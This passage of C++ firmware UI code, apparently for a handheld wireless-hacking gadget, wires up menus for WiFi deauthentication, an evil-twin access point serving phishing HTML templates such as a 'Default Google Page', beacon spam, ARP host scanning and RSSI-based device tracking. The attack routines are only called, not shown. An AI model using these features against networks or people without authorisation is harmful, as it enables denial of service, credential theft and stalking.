    lv_obj_add_event_cb(btn_close, led_close_cb, LV_EVENT_CLICKED, nullptr);

    const int CONTENT_Y = ROW_Y + BTN_H + 6;
    const int CONTENT_H = SCREEN_HEIGHT - CONTENT_Y - SAFE_BOTTOM;

    led_content_panel = lv_obj_create(led_modal);
    lv_obj_set_size(led_content_panel, SCREEN_WIDTH - SAFE_LEFT - SAFE_RIGHT, CONTENT_H);
    lv_obj_set_pos(led_content_panel, SAFE_LEFT, CONTENT_Y);
    lv_obj_set_style_bg_color(led_content_panel, BG, 0);
    lv_obj_set_style_bg_opa(led_content_panel, LV_OPA_COVER, 0);
    lv_obj_set_style_border_color(led_content_panel, D, 0);
    lv_obj_set_style_border_width(led_content_panel, 1, 0);
    lv_obj_set_style_pad_all(led_content_panel, 4, 0);
    lv_obj_clear_flag(led_content_panel, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t* init_lbl = lv_label_create(led_content_panel);
    lv_label_set_text(init_lbl, "Tap SCAN to discover local LED signs");
    lv_obj_set_style_text_color(init_lbl, D, 0);
    lv_obj_set_style_text_font(init_lbl, &lv_font_montserrat_14, 0);
    lv_obj_center(init_lbl);
#endif
}

static void arp_rescan_cb(lv_event_t *e) {
    haptic_click();
    lv_obj_t* btn = (lv_obj_t*)lv_event_get_target(e);
    lv_obj_t* modal = lv_obj_get_parent(lv_obj_get_parent(btn));
    lv_obj_delete(modal);
    if (scr) lv_obj_invalidate(scr);

    if (lbl_status) lv_label_set_text(lbl_status, "ARP SCANNING...");
    lv_obj_set_style_text_color(lbl_status, G, 0);
    recon_request_arp_scan();
}

static void arp_btn_cb(lv_event_t *e) {
    if (e) haptic_click();
    if (recon_is_arp_scanning()) {
        if (lbl_status) lv_label_set_text(lbl_status, "ARP SCAN IN PROGRESS");
        lv_obj_set_style_text_color(lbl_status, G, 0);
        return;
    }
    int ac = recon_arp_count();
    if (ac == 0) {
        if (lbl_status) lv_label_set_text(lbl_status, "ARP SCANNING...");
        lv_obj_set_style_text_color(lbl_status, G, 0);
        recon_request_arp_scan();
        return;
    }
    lv_obj_t* modal = create_modal("NETWORK HOSTS");
    lv_obj_t* list = lv_list_create(modal);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_size(list, 308, 136);
    lv_obj_set_pos(list, 2, 20);
    lv_obj_set_style_pad_all(list, 2, 0);
    lv_obj_set_style_pad_row(list, 2, 0);
#else
    lv_obj_set_size(list, 350, 350);
    lv_obj_align(list, LV_ALIGN_BOTTOM_MID, 0, 0);
#endif
    lv_obj_set_style_bg_color(list, BG, 0);
    lv_obj_set_style_border_width(list, 0, 0);

    lv_obj_t* close_btn = lv_list_add_button(list, nullptr, "[ BACK / CLOSE ]");
    lv_obj_set_style_bg_color(close_btn, BG, 0);
    lv_obj_set_style_text_color(lv_obj_get_child(close_btn, 0), lv_color_hex(0xFF3300), 0);
    lv_obj_add_event_cb(close_btn, close_modal_cb, LV_EVENT_CLICKED, nullptr);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_height(close_btn, 24);
    lv_obj_set_style_text_font(lv_obj_get_child(close_btn, 0), &tembed_font_bold_12, 0);
    tembed_style_focus(close_btn);
#endif

    lv_obj_t* rescan_btn = lv_list_add_button(list, nullptr, LV_SYMBOL_REFRESH " [ RE-SCAN ]");
    lv_obj_set_style_bg_color(rescan_btn, BG, 0);
    lv_obj_set_style_text_color(lv_obj_get_child(rescan_btn, 0), G, 0);
    lv_obj_add_event_cb(rescan_btn, arp_rescan_cb, LV_EVENT_CLICKED, nullptr);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_height(rescan_btn, 24);
    lv_obj_set_style_text_font(lv_obj_get_child(rescan_btn, 0), &tembed_font_bold_12, 0);
    tembed_style_focus(rescan_btn);
#endif

    for (int i = 0; i < ac; i++) {
        const ArpDevice* d = recon_get_arp_device(i);
        if (!d) continue;
        char buf[64];
        snprintf(buf, sizeof(buf), "%s [%s]", d->ip, d->vendor);
        lv_obj_t* btn = lv_list_add_button(list, nullptr, buf);
        lv_obj_set_style_bg_color(btn, BG, 0);
        lv_obj_set_style_text_color(lv_obj_get_child(btn, 0), G, 0);
        lv_obj_add_event_cb(btn, ip_select_cb, LV_EVENT_CLICKED, (void*)d);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_height(btn, 24);
        lv_obj_set_style_text_font(lv_obj_get_child(btn, 0), &tembed_font_bold_12, 0);
        tembed_style_focus(btn);
#endif
    }
#ifdef ARDUINO_T_EMBED_CC1101
    tembed_focus_obj(close_btn);
#endif
}

static void deauth_target_selected_cb(lv_event_t *e) {
    haptic_click();
    lv_obj_t* item = (lv_obj_t*)lv_event_get_target(e);
    const char* bssid = (const char*)lv_event_get_user_data(e);
    int channel = (intptr_t)lv_obj_get_user_data(item);

    recon_request_deauth(bssid, channel);

    lv_obj_t* modal = lv_obj_get_parent(lv_obj_get_parent(item));
    lv_obj_delete(modal);
}

static void deauth_sniff_selected_cb(lv_event_t *e) {
    haptic_click();
    lv_obj_t* item = (lv_obj_t*)lv_event_get_target(e);
    recon_request_deauth_detect();
    deauth_radar_open_overlay();

    lv_obj_t* modal = lv_obj_get_parent(lv_obj_get_parent(item));
    lv_obj_delete(modal);
}

static void deauth_btn_cb(lv_event_t *e) {
    (void)e;
    haptic_click();
    int wc = recon_wifi_count();
    if (wc == 0) {
        lv_label_set_text(lbl_status, "SCAN WIFI FIRST!");
        lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF3300), 0);
        return;
    }

    lv_obj_t* modal = create_modal("SELECT TARGET AP");
    lv_obj_t* list = lv_list_create(modal);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_size(list, 308, 136);
    lv_obj_set_pos(list, 2, 20);
    lv_obj_set_style_pad_all(list, 2, 0);
    lv_obj_set_style_pad_row(list, 2, 0);
#else
    lv_obj_set_size(list, 350, 350);
    lv_obj_align(list, LV_ALIGN_BOTTOM_MID, 0, 0);
#endif
    lv_obj_set_style_bg_color(list, BG, 0);
    lv_obj_set_style_border_width(list, 0, 0);

#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_t* close_btn = lv_list_add_button(list, nullptr, "[ CLOSE ]");
    lv_obj_set_height(close_btn, 24);
    lv_obj_set_style_bg_color(close_btn, BG, 0);
    lv_obj_set_style_text_color(lv_obj_get_child(close_btn, 0), lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(lv_obj_get_child(close_btn, 0), &tembed_font_bold_12, 0);
    lv_obj_add_event_cb(close_btn, close_modal_cb, LV_EVENT_CLICKED, nullptr);
    tembed_style_focus(close_btn);
#endif

    lv_obj_t* sniff_btn = lv_list_add_button(list, nullptr, "[ SNIFFING DEAUTH ]");
    lv_obj_set_style_bg_color(sniff_btn, BG, 0);
    lv_obj_set_style_text_color(lv_obj_get_child(sniff_btn, 0), G, 0);
    lv_obj_add_event_cb(sniff_btn, deauth_sniff_selected_cb, LV_EVENT_CLICKED, nullptr);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_height(sniff_btn, 24);
    lv_obj_set_style_text_font(lv_obj_get_child(sniff_btn, 0), &tembed_font_bold_12, 0);
    tembed_style_focus(sniff_btn);
#endif

    for (int i = 0; i < wc; i++) {
        const ReconWiFi* net = recon_get_wifi(i);
        if (!net) continue;
        char buf[128];
        const char* diag = "Open:No PMF";
        if (strcmp(net->auth, "WPA3") == 0 || strcmp(net->auth, "WPA2/3") == 0) {
            diag = "WPA3:PMF Req";
        } else if (strcmp(net->auth, "WPA2") == 0 || strcmp(net->auth, "WPA/2") == 0 || strcmp(net->auth, "WPA") == 0) {
            diag = "WPA2:PMF Opt";
        } else if (strcmp(net->auth, "WEP") == 0) {
            diag = "WEP:No PMF";
        }
        snprintf(buf, sizeof(buf), "%s (CH%d, %ddBm) [%s]", net->ssid, net->channel, net->rssi, diag);

        lv_obj_t* btn = lv_list_add_button(list, nullptr, buf);
        lv_obj_set_style_bg_color(btn, BG, 0);
        lv_obj_set_style_text_color(lv_obj_get_child(btn, 0), G, 0);
        lv_obj_set_user_data(btn, (void*)(intptr_t)net->channel);
        lv_obj_add_event_cb(btn, deauth_target_selected_cb, LV_EVENT_CLICKED, (void*)net->bssid);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_height(btn, 24);
        lv_obj_set_style_text_font(lv_obj_get_child(btn, 0), &tembed_font_bold_12, 0);
        tembed_style_focus(btn);
#endif
    }
#ifdef ARDUINO_T_EMBED_CC1101
    tembed_focus_obj(sniff_btn);
#endif
}

static void evil_twin_html_selected_cb(lv_event_t *e) {
    haptic_click();
    lv_obj_t* item = (lv_obj_t*)lv_event_get_target(e);
    const char* path = (const char*)lv_event_get_user_data(e);

    recon_request_evil_twin_full(et_sel_ssid, et_sel_channel, et_sel_bssid, path);

    lv_obj_t* modal = lv_obj_get_parent(lv_obj_get_parent(item));
    lv_obj_delete(modal);
}

static void evil_twin_target_selected_cb(lv_event_t *e) {
    haptic_click();
    lv_obj_t* item = (lv_obj_t*)lv_event_get_target(e);
    const ReconWiFi* net = (const ReconWiFi*)lv_event_get_user_data(e);

    strncpy(et_sel_ssid, net->ssid, sizeof(et_sel_ssid)-1);
    strncpy(et_sel_bssid, net->bssid, sizeof(et_sel_bssid)-1);
    et_sel_channel = net->channel;

    lv_obj_t* first_modal = lv_obj_get_parent(lv_obj_get_parent(item));
    lv_obj_delete(first_modal);

    lv_obj_t* modal = create_modal("SELECT WEB TEMPLATE");
    lv_obj_t* list = lv_list_create(modal);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_size(list, 308, 136);
    lv_obj_set_pos(list, 2, 20);
    lv_obj_set_style_pad_all(list, 2, 0);
    lv_obj_set_style_pad_row(list, 2, 0);
#else
    lv_obj_set_size(list, 350, 350);
    lv_obj_align(list, LV_ALIGN_BOTTOM_MID, 0, 0);
#endif
    lv_obj_set_style_bg_color(list, BG, 0);
    lv_obj_set_style_border_width(list, 0, 0);

#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_t* close_btn = lv_list_add_button(list, nullptr, "[ CLOSE ]");
    lv_obj_set_height(close_btn, 24);
    lv_obj_set_style_bg_color(close_btn, BG, 0);
    lv_obj_set_style_text_color(lv_obj_get_child(close_btn, 0), lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(lv_obj_get_child(close_btn, 0), &tembed_font_bold_12, 0);
    lv_obj_add_event_cb(close_btn, close_modal_cb, LV_EVENT_CLICKED, nullptr);
    tembed_style_focus(close_btn);
#endif

    bool added_any = false;
    File root = SD.open("/html");
    if (root && root.isDirectory()) {
        File file = root.openNextFile();
        while (file) {
            if (!file.isDirectory()) {
                std::string fname = file.name();
                if (fname.find(".html") != std::string::npos || fname.find(".htm") != std::string::npos) {
                    char* full_path = (char*)malloc(128);
                    snprintf(full_path, 128, "/html/%s", file.name());

                    lv_obj_t* btn = lv_list_add_button(list, nullptr, file.name());
                    lv_obj_set_style_bg_color(btn, BG, 0);
                    lv_obj_set_style_text_color(lv_obj_get_child(btn, 0), G, 0);
                    lv_obj_add_event_cb(btn, evil_twin_html_selected_cb, LV_EVENT_CLICKED, (void*)full_path);
#ifdef ARDUINO_T_EMBED_CC1101
                    lv_obj_set_height(btn, 24);
                    lv_obj_set_style_text_font(lv_obj_get_child(btn, 0), &tembed_font_bold_12, 0);
                    tembed_style_focus(btn);
#endif
                    added_any = true;
                }
            }
            file = root.openNextFile();
        }
        root.close();
    }

    lv_obj_t* btn_def = lv_list_add_button(list, nullptr, "[Default Google Page]");
    lv_obj_set_style_bg_color(btn_def, BG, 0);
    lv_obj_set_style_text_color(lv_obj_get_child(btn_def, 0), G, 0);
    lv_obj_add_event_cb(btn_def, evil_twin_html_selected_cb, LV_EVENT_CLICKED, (void*)"");
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_height(btn_def, 24);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_def, 0), &tembed_font_bold_12, 0);
    tembed_style_focus(btn_def);
    tembed_focus_obj(btn_def);
#endif
}

static void evil_twin_btn_cb(lv_event_t *e) {
    (void)e;
    haptic_click();
    int wc = recon_wifi_count();
    if (wc == 0) {
        lv_label_set_text(lbl_status, "SCAN WIFI FIRST!");
        lv_obj_set_style_text_color(lbl_status, lv_color_hex(0xFF3300), 0);
        return;
    }

    lv_obj_t* modal = create_modal("SELECT TARGET AP");
    lv_obj_t* list = lv_list_create(modal);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_set_size(list, 308, 136);
    lv_obj_set_pos(list, 2, 20);
    lv_obj_set_style_pad_all(list, 2, 0);
    lv_obj_set_style_pad_row(list, 2, 0);
#else
    lv_obj_set_size(list, 350, 350);
    lv_obj_align(list, LV_ALIGN_BOTTOM_MID, 0, 0);
#endif
    lv_obj_set_style_bg_color(list, BG, 0);
    lv_obj_set_style_border_width(list, 0, 0);

#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_t* close_btn = lv_list_add_button(list, nullptr, "[ CLOSE ]");
    lv_obj_set_height(close_btn, 24);
    lv_obj_set_style_bg_color(close_btn, BG, 0);
    lv_obj_set_style_text_color(lv_obj_get_child(close_btn, 0), lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(lv_obj_get_child(close_btn, 0), &tembed_font_bold_12, 0);
    lv_obj_add_event_cb(close_btn, close_modal_cb, LV_EVENT_CLICKED, nullptr);
    tembed_style_focus(close_btn);
#endif

    for (int i = 0; i < wc; i++) {
        const ReconWiFi* net = recon_get_wifi(i);
        if (!net) continue;
        char buf[80];
        snprintf(buf, sizeof(buf), "%s (CH%d)", net->ssid, net->channel);

        lv_obj_t* btn = lv_list_add_button(list, nullptr, buf);
        lv_obj_set_style_bg_color(btn, BG, 0);
        lv_obj_set_style_text_color(lv_obj_get_child(btn, 0), G, 0);
        lv_obj_add_event_cb(btn, evil_twin_target_selected_cb, LV_EVENT_CLICKED, (void*)net);
#ifdef ARDUINO_T_EMBED_CC1101
        lv_obj_set_height(btn, 24);
        lv_obj_set_style_text_font(lv_obj_get_child(btn, 0), &tembed_font_bold_12, 0);
        tembed_style_focus(btn);
#endif
    }
#ifdef ARDUINO_T_EMBED_CC1101
    tembed_focus_obj(close_btn);
#endif
}

static lv_obj_t* kbd_container = nullptr;
static lv_obj_t* ta_input = nullptr;
static lv_obj_t* original_ta = nullptr;

static void kb_event_cb(lv_event_t *e) {
    lv_event_code_t code = lv_event_get_code(e);
    if (code == LV_EVENT_READY) {
        haptic_click();
        if (original_ta && ta_input) {
            const char* txt = lv_textarea_get_text(ta_input);
            lv_textarea_set_text(original_ta, txt);
            int idx = (intptr_t)lv_obj_get_user_data(original_ta);
            strncpy(beacon_names[idx], txt, BEACON_SSID_LEN - 1);
            beacon_names[idx][BEACON_SSID_LEN - 1] = '\0';
        }
        if (kbd_container) {
            lv_obj_delete(kbd_container);
            kbd_container = nullptr;
        }
        ta_input = nullptr;
        original_ta = nullptr;
        if (scr) lv_obj_invalidate(scr);
    } else if (code == LV_EVENT_CANCEL) {
        haptic_click();
        if (kbd_container) {
            lv_obj_delete(kbd_container);
            kbd_container = nullptr;
        }
        ta_input = nullptr;
        original_ta = nullptr;
        if (scr) lv_obj_invalidate(scr);
    }
}

static void ta_clicked_cb(lv_event_t *e) {
    haptic_click();
    lv_obj_t* ta = (lv_obj_t*)lv_event_get_target(e);
    original_ta = ta;
    int idx = (intptr_t)lv_obj_get_user_data(ta);

    if (kbd_container) {
        lv_obj_delete(kbd_container);
        kbd_container = nullptr;
    }

    kbd_container = lv_obj_create(scr);
#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_remove_style_all(kbd_container);
    lv_obj_set_size(kbd_container, 320, 170);
    lv_obj_set_pos(kbd_container, 0, 0);
    lv_obj_set_style_bg_color(kbd_container, BG, 0);
    lv_obj_set_style_bg_opa(kbd_container, LV_OPA_COVER, 0);
    lv_obj_clear_flag(kbd_container, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t *title = lv_label_create(kbd_container);
    char title_text[64];
    snprintf(title_text, sizeof(title_text), "Enter SSID %d:", idx + 1);
    lv_label_set_text(title, title_text);
    lv_obj_set_style_text_color(title, G, 0);
    lv_obj_set_style_text_font(title, &tembed_font_bold_14, 0);
    lv_obj_align(title, LV_ALIGN_TOP_LEFT, 4, 2);

    ta_input = lv_textarea_create(kbd_container);
    lv_textarea_set_one_line(ta_input, true);
    lv_textarea_set_max_length(ta_input, 32);
    lv_obj_set_size(ta_input, 312, 28);
    lv_obj_align(ta_input, LV_ALIGN_TOP_LEFT, 4, 20);
    lv_textarea_set_text(ta_input, beacon_names[idx]);

    lv_obj_t *kb = lv_keyboard_create(kbd_container);
    lv_keyboard_set_textarea(kb, ta_input);
    lv_obj_set_size(kb, 312, 116);
    lv_obj_align(kb, LV_ALIGN_TOP_LEFT, 4, 52);
    lv_obj_add_event_cb(kb, kb_event_cb, LV_EVENT_ALL, nullptr);
    style_pipboy_keyboard(kb, ta_input);

    lv_obj_set_style_text_font(ta_input, &tembed_font_bold_14, 0);
    lv_obj_set_style_pad_all(ta_input, 4, 0);
    lv_obj_set_style_border_color(ta_input, G, 0);
    lv_obj_set_style_border_width(ta_input, 2, 0);
    tembed_focus_keyboard(kb, true);
#else
    lv_obj_set_size(kbd_container, 410, 502);
    lv_obj_set_pos(kbd_container, 0, 0);
    lv_obj_set_style_bg_color(kbd_container, BG, 0);
    lv_obj_set_style_bg_opa(kbd_container, LV_OPA_COVER, 0);
    lv_obj_set_style_pad_all(kbd_container, 10, 0);
    lv_obj_clear_flag(kbd_container, LV_OBJ_FLAG_SCROLLABLE);

    lv_obj_t *title = lv_label_create(kbd_container);
    char title_text[64];
    snprintf(title_text, sizeof(title_text), "Enter SSID %d:", idx + 1);
    lv_label_set_text(title, title_text);
    lv_obj_set_style_text_color(title, G, 0);
    lv_obj_set_style_text_font(title, &lv_font_montserrat_18, 0);
    lv_obj_align(title, LV_ALIGN_TOP_MID, 0, SAFE_TOP + 10);

    ta_input = lv_textarea_create(kbd_container);
    lv_textarea_set_one_line(ta_input, true);
    lv_textarea_set_max_length(ta_input, 32);
    lv_obj_set_size(ta_input, 410 - 40, 50);
    lv_obj_align(ta_input, LV_ALIGN_TOP_MID, 0, SAFE_TOP + 50);
    lv_textarea_set_text(ta_input, beacon_names[idx]);

    lv_obj_set_style_bg_color(ta_input, BG, 0);
    lv_obj_set_style_text_color(ta_input, G, 0);
    lv_obj_set_style_border_color(ta_input, G, 0);
    lv_obj_set_style_border_width(ta_input, 1, 0);
    lv_obj_set_style_radius(ta_input, 0, 0);
    lv_obj_set_style_text_font(ta_input, &lv_font_montserrat_18, 0);

    lv_obj_t *kb = lv_keyboard_create(kbd_container);
    lv_keyboard_set_textarea(kb, ta_input);
    lv_obj_set_size(kb, 410 - 20, 260);
    lv_obj_align(kb, LV_ALIGN_BOTTOM_MID, 0, -SAFE_BOTTOM);
    lv_obj_add_event_cb(kb, kb_event_cb, LV_EVENT_ALL, nullptr);
    style_pipboy_keyboard(kb, ta_input);
#endif
}

static void beacon_start_cb(lv_event_t *e) {
    haptic_click();
    lv_obj_t* item = (lv_obj_t*)lv_event_get_target(e);
    lv_obj_t* modal = lv_obj_get_parent(item);

    int count = 0;
    char temp_ssids[BEACON_SSID_COUNT][BEACON_SSID_LEN];

    for (int i = 0; i < BEACON_SSID_COUNT; i++) {
        if (strlen(beacon_names[i]) > 0) {
            strncpy(temp_ssids[count], beacon_names[i], BEACON_SSID_LEN - 1);
            temp_ssids[count][BEACON_SSID_LEN - 1] = '\0';
            count++;
        }
    }

    if (kbd_container) {
        lv_obj_delete(kbd_container);
        kbd_container = nullptr;
        ta_input = nullptr;
        original_ta = nullptr;
    }

    if (count > 0) {
        recon_request_beacon_spam(temp_ssids, count);
        if (lbl_status) lv_label_set_text(lbl_status, "BEACON SPAMMING...");
    } else {
        if (lbl_status) lv_label_set_text(lbl_status, "EMPTY SSIDs");
    }
    lv_obj_delete(modal);
}

static void beacon_btn_cb(lv_event_t *e) {
    (void)e;
    haptic_click();

    lv_obj_t* modal = create_modal("CONFIG BEACON SPAM");

#ifdef ARDUINO_T_EMBED_CC1101
    lv_obj_t* btn_start = tembed_make_btn(modal, 150, 22, "START SPAM", beacon_start_cb);
    lv_obj_set_pos(btn_start, 4, 18);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_start, 0), &tembed_font_bold_12, 0);

    lv_obj_t* btn_close = tembed_make_btn(modal, 150, 22, "CLOSE", close_modal_cb);
    lv_obj_set_pos(btn_close, 158, 18);
    lv_obj_set_style_border_color(btn_close, lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_color(lv_obj_get_child(btn_close, 0), lv_color_hex(0xFF3300), 0);
    lv_obj_set_style_text_font(lv_obj_get_child(btn_close, 0), &tembed_font_bold_12, 0);

    lv_obj_t* list = lv_list_create(modal);
    lv_obj_set_size(list, 308, 112);
    lv_obj_set_pos(list, 2, 44);
    lv_obj_set_style_bg_color(list, BG, 0);
    lv_obj_set_style_border_width(list, 0, 0);
    lv_obj_set_style_pad_all(list, 2, 0);
    lv_obj_set_style_pad_row(list, 2, 0);

    for (int i = 0; i < BEACON_SSID_COUNT; i++) {
        lv_obj_t* row = lv_obj_create(list);
        lv_obj_remove_style_all(row);
        lv_obj_set_size(row, 300, 28);
        lv_obj_clear_flag(row, LV_OBJ_FLAG_SCROLLABLE);

        lv_obj_t* ta = lv_textarea_create(row);
        lv_obj_set_size(ta, 294, 24);
        lv_obj_align(ta, LV_ALIGN_CENTER, 0, 0);
        lv_textarea_set_one_line(ta, true);
        lv_textarea_set_max_length(ta, 32);
        lv_textarea_set_placeholder_text(ta, ("SSID " + std::to_string(i + 1)).c_str());
        lv_textarea_set_text(ta, beacon_names[i]);
        lv_obj_set_user_data(ta, (void*)(intptr_t)i);
        lv_obj_add_event_cb(ta, ta_clicked_cb, LV_EVENT_CLICKED, nullptr);
        style_pipboy_textarea(ta);
        tembed_style_focus(ta);
    }
    tembed_focus_obj(btn_start);
#else
    lv_obj_t* btn_start = make_btn(modal, 10, 30, 350, 48, "START BEACON SPAM", beacon_start_cb);
    lv_obj_align(btn_start, LV_ALIGN_TOP_MID, 0, 20);

    lv_obj_t* list = lv_list_create(modal);
    lv_obj_set_size(list, 350, 310);
    lv_obj_align(list, LV_ALIGN_BOTTOM_MID, 0, 0);
    lv_obj_set_style_bg_color(list, BG, 0);
    lv_obj_set_style_border_width(list, 0, 0);

    for (int i = 0; i < BEACON_SSID_COUNT; i++) {
        lv_obj_t* row = lv_obj_create(list);
        lv_obj_remove_style_all(row);
        lv_obj_set_size(row, 340, 50);
        lv_obj_clear_flag(row, LV_OBJ_FLAG_SCROLLABLE);

        lv_obj_t* ta = lv_textarea_create(row);
        lv_obj_set_size(ta, 330, 42);
        lv_obj_align(ta, LV_ALIGN_CENTER, 0, 0);
        lv_textarea_set_one_line(ta, true);
        lv_textarea_set_max_length(ta, 32);
        lv_textarea_set_placeholder_text(ta, ("SSID " + std::to_string(i + 1)).c_str());
        lv_textarea_set_text(ta, beacon_names[i]);
        lv_obj_set_user_data(ta, (void*)(intptr_t)i);
        lv_obj_add_event_cb(ta, ta_clicked_cb, LV_EVENT_CLICKED, nullptr);

        lv_obj_set_style_bg_color(ta, BG, 0);
        lv_obj_set_style_text_color(ta, G, 0);
        lv_obj_set_style_border_color(ta, D, 0);
        lv_obj_set_style_border_width(ta, 1, 0);
        lv_obj_set_style_radius(ta, 0, 0);
        lv_obj_set_style_text_color(ta, D, LV_PART_TEXTAREA_PLACEHOLDER);
    }
#endif
}

static void geiger_audio_click(void) {
    instance.powerControl(POWER_SPEAK, true);
    instance.player.configureTX(44100, I2S_DATA_BIT_WIDTH_16BIT, I2S_SLOT_MODE_STEREO);
    int16_t click_buf[64 * 2];
    for (int i = 0; i < 64; i++) {
        int16_t val = (i < 12) ? (28000 - i * 2000) : 0;
        click_buf[i * 2]     = val;
        click_buf[i * 2 + 1] = val;
    }
    instance.player.write((const uint8_t*)click_buf, sizeof(click_buf));
}

static void close_ble_radar_overlay(void) {
    if (ble_radar_timer) {
        lv_timer_delete(ble_radar_timer);
        ble_radar_timer = nullptr;
    }
    if (ble_radar_overlay) {
        lv_obj_delete(ble_radar_overlay);
        ble_radar_overlay = nullptr;
    }
    ble_radar_bar_cont = nullptr;
    ble_radar_bar_fill = nullptr;
    ble_radar_lbl_bar_text = nullptr;
    ble_radar_lbl_dist = nullptr;
    ble_radar_cont_log = nullptr;
    ble_radar_lbl_log = nullptr;
    ble_radar_lbl_name = nullptr;
    ble_radar_lbl_mac = nullptr;
}

static float calculate_ble_distance(int rssi) {
    if (rssi >= 0) return 0.1f;
    float path_loss_exponent = 2.2f;
    float measured_power = -59.0f;
    float dist = powf(10.0f, (measured_power - (float)rssi) / (10.0f * path_loss_exponent));
    if (dist < 0.2f) dist = 0.2f;
    if (dist > 30.0f) dist = 30.0f;
    return dist;
}

static void update_ble_radar_ui(int rssi) {
    if (!ble_radar_overlay || !ble_radar_bar_cont) return;

    ble_radar_last_rssi = rssi;

    int bar_val = (rssi + 100) * 100 / 70;
    if (bar_val < 5) bar_val = 5;
    if (bar_val > 100) bar_val = 100;

#ifdef ARDUINO_T_EMBED_CC1101
    int fill_w = (146 * bar_val) / 100;
#else
    int fill_w = (350 * bar_val) / 100;
#endif
    if (ble_radar_bar_fill) {
        lv_obj_set_width(ble_radar_bar_fill, fill_w);
        if (bar_val > 70) {
            lv_obj_set_style_bg_color(ble_radar_bar_fill, G, 0);
        } else if (bar_val > 40) {
            lv_obj_set_style_bg_color(ble_radar_bar_fill, D, 0);
        } else {
            lv_obj_set_style_bg_color(ble_radar_bar_fill, lv_color_hex(PIPBOY_GREEN_DARK), 0);
        }
    }

    char bar_txt[48];
    snprintf(bar_txt, sizeof(bar_txt), "RSSI: %d dBm  [%d%%]", rssi, bar_val);
    if (ble_radar_lbl_bar_text) {
        lv_label_set_text(ble_radar_lbl_bar_text, bar_txt);
    }

    float dist_m = calculate_ble_distance(rssi);
    char dist_str[64];
    if (dist_m < 1.0f) {
        snprintf(dist_str, sizeof(dist_str), "DISTANCE: ~%.1f m  %s(VERY CLOSE)#", dist_m, RC_G);
    } else if (dist_m < 4.0f) {
        snprintf(dist_str, sizeof(dist_str), "DISTANCE: ~%.1f m  %s(NEARBY)#", dist_m, RC_D);
    } else {
        snprintf(dist_str, sizeof(dist_str), "DISTANCE: ~%.1f m  %s(FAR)#", dist_m, RC_D);
    }
    if (ble_radar_lbl_dist) {
        lv_label_set_text(ble_radar_lbl_dist, dist_str);
    }

    char time_str[16];
    struct tm timeinfo;
    time_t now = time(nullptr);
    localtime_r(&now, &timeinfo);
    snprintf(time_str, sizeof(time_str), "%02d:%02d:%02d", timeinfo.tm_hour, timeinfo.tm_min, timeinfo.tm_sec);

    char log_entry[128];
    snprintf(log_entry, sizeof(log_entry), "[%s] SGN:%ddBm DIST:~%.1fm | %s\n",
             time_str, rssi, dist_m, (dist_m < 1.0f) ? "VERY CLOSE" : ((dist_m < 4.0f) ? "NEARBY" : "FAR"));

    size_t cur_len = strlen(ble_radar_log_buf);
    size_t entry_len = strlen(log_entry);
    if (cur_len + entry_len < sizeof(ble_radar_log_buf) - 1) {
        strcat(ble_radar_log_buf, log_entry);
    } else {
        char *nl = strchr(ble_radar_log_buf, '\n');
        if (nl) {
            memmove(ble_radar_log_buf, nl + 1, strlen(nl + 1) + 1);
        } else {
            ble_radar_log_buf[0] = '\0';
        }
        strncat(ble_radar_log_buf, log_entry, sizeof(ble_radar_log_buf) - strlen(ble_radar_log_buf) - 1);
    }

    if (ble_radar_lbl_log) {
        lv_label_set_text(ble_radar_lbl_log, ble_radar_log_buf);
    }
    if (ble_radar_cont_log) {
        lv_obj_scroll_to_y(ble_radar_cont_log, LV_COORD_MAX, LV_ANIM_ON);
    }

    if (rssi > -75) {
        geiger_audio_click();
    }
}

static void ble_radar_timer_cb(lv_timer_t* t) {
    if (!ble_radar_overlay) return;

    if (ble_radar_is_wifi) {
        int count = recon_wifi_count();
        for (int i = 0; i < count; i++) {
            const ReconWiFi* ap = recon_get_wifi(i);
            if (ap && strcmp(ap->bssid, ble_radar_target_mac) == 0) {
                update_ble_radar_ui(ap->rssi);
                break;
            }
        }
        if (!recon_is_wifi_scanning()) {
            recon_request_wifi_scan();
        }
        return;
    }

    int count = recon_ble_count();
    for (int i = 0; i < count; i++) {
        const BleDevice* d = recon_get_ble(i);
        if (d && strcmp(d->mac, ble_radar_target_mac) == 0) {
            update_ble_radar_ui(d->rssi);
            break;
        }
    }

    if (!recon_is_scanning()) {
        recon_request_ble_scan(2);
    }
}

static void open_ble_radar_overlay_common(int initial_rssi, const char* title_txt);

static void open_ble_radar_overlay(const BleDevice* dev) {
    if (!dev) return;

    close_ble_radar_overlay();
    ble_radar_is_wifi = false;

    strncpy(ble_radar_target_mac, dev->mac, sizeof(ble_radar_target_mac) - 1);
    strncpy(ble_radar_target_name, dev->name[0] ? dev->name : "UNKNOWN DEVICE", sizeof(ble_radar_target_name) - 1);

    if (dev->is_meshtastic) strncpy(ble_radar_target_type, "[MESHTASTIC]", sizeof(ble_radar_target_type)-1);
    else if (dev->is_meshcore) strncpy(ble_radar_target_type, "[MESHCORE]", sizeof(ble_radar_target_type)-1);
    else if (dev->is_flipper) strncpy(ble_radar_target_type, "[FLIPPER]", sizeof(ble_radar_target_type)-1);
    else if (dev->is_camera) strncpy(ble_radar_target_type, dev->camera_type[0] ? dev->camera_type : "[CAMERA]", sizeof(ble_radar_target_type)-1);
